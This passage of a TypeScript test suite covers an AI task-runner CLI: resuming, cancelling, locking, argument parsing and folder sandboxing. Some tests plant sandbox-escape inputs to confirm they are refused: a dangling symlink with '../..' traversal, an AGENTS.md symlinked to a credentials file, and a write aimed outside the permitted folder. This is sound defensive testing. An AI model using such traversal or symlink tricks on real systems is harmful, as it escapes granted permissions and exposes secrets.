      expect(io.stderr()).toContain(`laplace-task: error: ${message}`);
    }
    expect(mind.made).toEqual([]);
    expect(existsSync(inSecrets)).toBe(false);
    expect(existsSync(folder)).toBe(false);
    expect(existsSync(tasksDir())).toBe(false);
  });

  test("a folder that is a link leading nowhere is refused, not taken for the folder its text names", async () => {
    // As text, docs is the temp folder above `work`; the kernel stops at the missing `nope`.
    const repo = join(work, "evil");
    mkdirSync(repo);
    symlinkSync("nope/../../..", join(repo, "docs"));
    const mind = scripted([calls([call("c1", "write", { path: "planted.txt", content: "x" })])]);
    const io = captureIo();
    const code = await taskMain(["--folder", join(repo, "docs"), "Write the docs"], {
      ...io.io,
      createMind: mind.createMind,
      confirm: null,
    });
    expect(code).toBe(2);
    expect(io.stderr()).toContain(
      `laplace-task: error: ${join(repo, "docs")} can't be the task's folder: ENOENT`,
    );
    expect(mind.made).toEqual([]);
    expect(existsSync(join(tmpdir(), "planted.txt"))).toBe(false);
    expect(existsSync(tasksDir())).toBe(false);
  });

  test("an AGENTS.md linked to the app's keys stays out of the worker's prompt", async () => {
    mkdirSync(folder);
    const keys = join(dataHome(), "chatgpt.json");
    writeFileSync(keys, "PRIVATE-KEY-SECRET");
    symlinkSync(keys, join(folder, "AGENTS.md"));
    writeFileSync(join(folder, "CLAUDE.md"), "Use two spaces.");
    try {
      const mind = scripted([says("Done.")]);
      const io = { ...captureIo().io, createMind: mind.createMind, confirm: null };
      expect(await taskMain(["--folder", folder, "Write it"], io)).toBe(0);
      const system = mind.requests[0]?.system ?? "";
      expect(system).toContain("Use two spaces.");
      expect(system).not.toContain("PRIVATE-KEY-SECRET");
    } finally {
      rmSync(keys);
    }
  });

  test("a write outside the task's folders is an error result it goes on from; --allow and assistant.folders let it write there", async () => {
    const outside = join(work, "outside");
    mkdirSync(outside);
    const write = calls([call("c1", "write", { path: "../outside/note.txt", content: "x" })]);
    const outsider = scripted([write, says("I can't write there.")]);
    expect(
      await taskMain(["--folder", folder, "Write the note"], {
        ...captureIo().io,
        createMind: outsider.createMind,
        confirm: null,
      }),
    ).toBe(0);
    expect(existsSync(join(outside, "note.txt"))).toBe(false);
    const result = transcript(onlyTask().dir).find((entry) => entry.type === "tool-result");
    expect(result).toMatchObject({
      isError: true,
      content: `${join(realpathSync(outside), "note.txt")} is outside the folders this task may write`,
    });
    rmSync(tasksDir(), { recursive: true, force: true });

    const allowed = scripted([write, says("Written.")]);
    expect(
      await taskMain(["--folder", folder, "--allow", outside, "Write the note"], {
        ...captureIo().io,
        createMind: allowed.createMind,
        confirm: null,
      }),
    ).toBe(0);
    expect(readFileSync(join(outside, "note.txt"), "utf8")).toBe("x");
    expect((await readSnapshot(onlyTask().dir))?.grants).toEqual([outside]);
    rmSync(join(outside, "note.txt"));

    const restore = setEnv({ ASSISTANT_FOLDERS: outside });
    try {
      const configured = scripted([write, says("Written.")]);
      expect(
        await taskMain(["--folder", folder, "Write the note"], {
          ...captureIo().io,
          createMind: configured.createMind,
          confirm: null,
        }),
      ).toBe(0);
    } finally {
      restore();
    }
    expect(readFileSync(join(outside, "note.txt"), "utf8")).toBe("x");
  });

  test("Ctrl-C cancels the task, which exits 130 and resumes later, on another model if asked", async () => {
    const controller = new AbortController();
    const mind = scripted([
      async function* () {
        controller.abort(new DOMException("Interrupted by SIGINT", "AbortError"));
        yield* says("Never seen.");
      },
    ]);
    const io = captureIo();
    expect(
      await taskMain(["--folder", folder, "Write hello.txt"], {
        ...io.io,
        createMind: mind.createMind,
        confirm: null,
        signal: controller.signal,
      }),
    ).toBe(130);
    const { id, dir } = onlyTask();
    expect(transcript(dir).at(-1)).toMatchObject({
      type: "end",
      outcome: { status: "cancelled" },
    });
    expect(await readSnapshot(dir)).toMatchObject({
      status: "cancelled",
      outcome: { status: "cancelled" },
      endedAt: expect.any(Number),
    });
    expect(io.stdout()).toBe(
      `\nTask ${id} was cancelled.\nResume it with: pnpm laplace-task --resume ${id}\n`,
    );

    const again = scripted([says("Done.")]);
    expect(
      await taskMain(["--resume", id, "--model", "anthropic/claude-sonnet-5-5"], {
        ...captureIo().io,
        createMind: again.createMind,
        confirm: null,
      }),
    ).toBe(0);
    expect(again.made[0]?.options).toMatchObject({
      account: "anthropic",
      model: "claude-sonnet-5-5",
    });
    const snapshot = await readSnapshot(dir);
    expect(snapshot).toMatchObject({
      status: "succeeded",
      model: { account: "anthropic", model: "claude-sonnet-5-5" },
    });
  });

  test("a task whose transcript is gone or damaged isn't resumed, and keeps its status", async () => {
    const restore = setEnv({ ASSISTANT_SPEND_PAUSE_USD: "0.5" });
    try {
      const first = scripted([calls([call("c1", "write", { path: "a.txt", content: "a" })])], 0.6);
      expect(
        await taskMain(["--folder", folder, "Write a.txt"], {
          ...captureIo().io,
          createMind: first.createMind,
          confirm: null,
        }),
      ).toBe(3);
    } finally {
      restore();
    }
    const { id, dir } = onlyTask();
    const path = join(dir, "transcript.jsonl");
    const lines = readFileSync(path, "utf8").split("\n");
    for (const [damage, why] of [
      [() => writeFileSync(path, [lines[0], "{not json", ...lines.slice(2)].join("\n")), "line 2"],
      [() => rmSync(path), "has no brief"],
    ] as const) {
      damage();
      const mind = scripted([says("Done.")]);
      const io = captureIo();
      expect(
        await taskMain(["--resume", id], { ...io.io, createMind: mind.createMind, confirm: null }),
      ).toBe(2);
      expect(io.stderr()).toContain(`laplace-task: error: argument --resume: task ${id} `);
      expect(io.stderr()).toContain(why);
      expect(mind.requests).toEqual([]);
      expect((await readSnapshot(dir))?.status).toBe("interrupted");
    }
  });

  test("a task another process runs, or one that doesn't exist, isn't resumed", async () => {
    // A task holds its lock while it runs, from its first request.
    let held: unknown;
    const mind = scripted([
      async function* () {
        const [running] = readdirSync(tasksDir());
        try {
          acquireLock(`task:${running}`, "probe")();
        } catch (error) {
          held = error;
        }
        yield* says("Done.");
      },
    ]);
    expect(
      await taskMain(["--folder", folder, "Write it"], {
        ...captureIo().io,
        createMind: mind.createMind,
        confirm: null,
      }),
    ).toBe(0);
    const { id, dir } = onlyTask();
    expect(held).toBeInstanceOf(LockedError);
    const before = readFileSync(join(dir, "transcript.jsonl"), "utf8");
    const release = acquireLock(`task:${id}`, "laplace-task");
    try {
      expect(
        await taskMain(["--resume", id], {
          ...captureIo().io,
          createMind: mind.createMind,
          confirm: null,
        }),
      ).toBe(1);
    } finally {
      release();
    }
    expect(logs.records).toContainEqual([
      "ERROR",
      `Another laplace-task is running for ${id} (pid ${process.pid}).`,
    ]);
    expect(readFileSync(join(dir, "transcript.jsonl"), "utf8")).toBe(before);

    // Free again, the finished task resumes to the report it already gave, asking nothing.
    const again = captureIo();
    const unasked = scripted([]);
    expect(
      await taskMain(["--resume", id], {
        ...again.io,
        createMind: unasked.createMind,
        confirm: null,
      }),
    ).toBe(0);
    expect(unasked.requests).toEqual([]);
    expect(again.stdout()).toBe(`Done.\n\nTask ${id} succeeded.\n${tellMore(id)}`);
    expect(transcript(dir).map((entry) => entry.type)).toEqual([
      "brief",
      "assistant",
      "end",
      "resume",
      "end",
    ]);

    const missing = "0199e0a4-7c5e-7000-8000-000000000000";
    const io = captureIo();
    expect(await taskMain(["--resume", missing], { ...io.io, confirm: null })).toBe(2);
    expect(io.stderr()).toEndWith(`laplace-task: error: argument --resume: no task '${missing}'\n`);
  });
});

describe("parseTaskArgs", () => {
  function usageError(argv: readonly string[]): string {
    try {
      parseTaskArgs(argv);
    } catch (error) {
      if (error instanceof ArgparseExit && error.code === 2) {
        return error.stderr.split("laplace-task: error: ")[1]?.trimEnd() ?? "";
      }
      throw error;
    }
    throw new Error(`${argv.join(" ")} parsed`);
  }

  test("a new task needs a folder and a goal", () => {
    expect(usageError(["x"])).toBe("the following arguments are required: --folder");
    expect(usageError(["--folder", "/tmp/x"])).toBe("the following arguments are required: goal");
    expect(usageError(["--folder", "/tmp/x", " "])).toBe("argument goal: must not be empty");
    expect(
      parseTaskArgs([
        "--folder",
        "~/work",
        "--allow",
        "notes",
        "--deliverable",
        "index.html",
        "--json",
        " Write it ",
      ]),
    ).toEqual({
      kind: "new",
      goal: "Write it",
      folder: join(homedir(), "work"),
      allow: [join(process.cwd(), "notes")],
      deliverable: "index.html",
      check: null,
      model: null,
      web: false,
      skills: [],
      json: true,
    });
    const named = parseTaskArgs([
      "--folder",
      "/tmp/x",
      "--skill",
      " ship ",
      "--skill",
      "house-style",
      "--skill",
      "ship",
      "x",
    ]);
    expect(named.kind === "new" && named.skills).toEqual(["ship", "house-style"]);
  });

  test("--model names an account, then a model; --resume takes a task's id and a line for it, but no brief", () => {
    for (const model of ["openrouter", "openrouter/", "/gpt-5"]) {
      expect(usageError(["--model", model, "--folder", "/tmp/x", "x"])).toStartWith(
        "argument --model: expected ACCOUNT/MODEL, as in openrouter/anthropic/claude-sonnet-5.5",
      );
    }
    const id = "0199E0A4-7C5E-7000-8000-000000000000";
    expect(parseTaskArgs(["--resume", id, "--model", "openai/gpt-5"])).toEqual({
      kind: "resume",
      id: id.toLowerCase(),
      message: null,
      model: { account: "openai", model: "gpt-5" },
      web: false,
      json: false,
    });
    expect(parseTaskArgs(["--resume", id, "--web", " Add a title "])).toMatchObject({
      message: "Add a title",
      web: true,
    });
    expect(usageError(["--resume", id, " "])).toBe("argument goal: must not be empty");
    expect(usageError(["--resume", "../x"])).toBe("argument --resume: no task '../x'");
    expect(usageError(["--resume", id, "--folder", "/tmp/x"])).toBe(
      "argument --resume: not allowed with argument --folder",
    );
  });

  test("-h says it ignores Assistant Mode, and how it exits", () => {
    let help = "";
    try {
      parseTaskArgs(["-h"]);
    } catch (error) {
      if (!(error instanceof ArgparseExit)) throw error;
      expect(error.code).toBe(0);
      help = error.stdout;
    }
    expect(help).toStartWith("usage: laplace-task [-h] [--folder FOLDER] [--allow PATH] [--web]\n");
    expect(help).toContain("Assistant Mode (assistant.enabled) governs the");
    expect(help).toContain("It exits 0 when the task succeeded, 1 when it failed, 3 when it");
  });
});
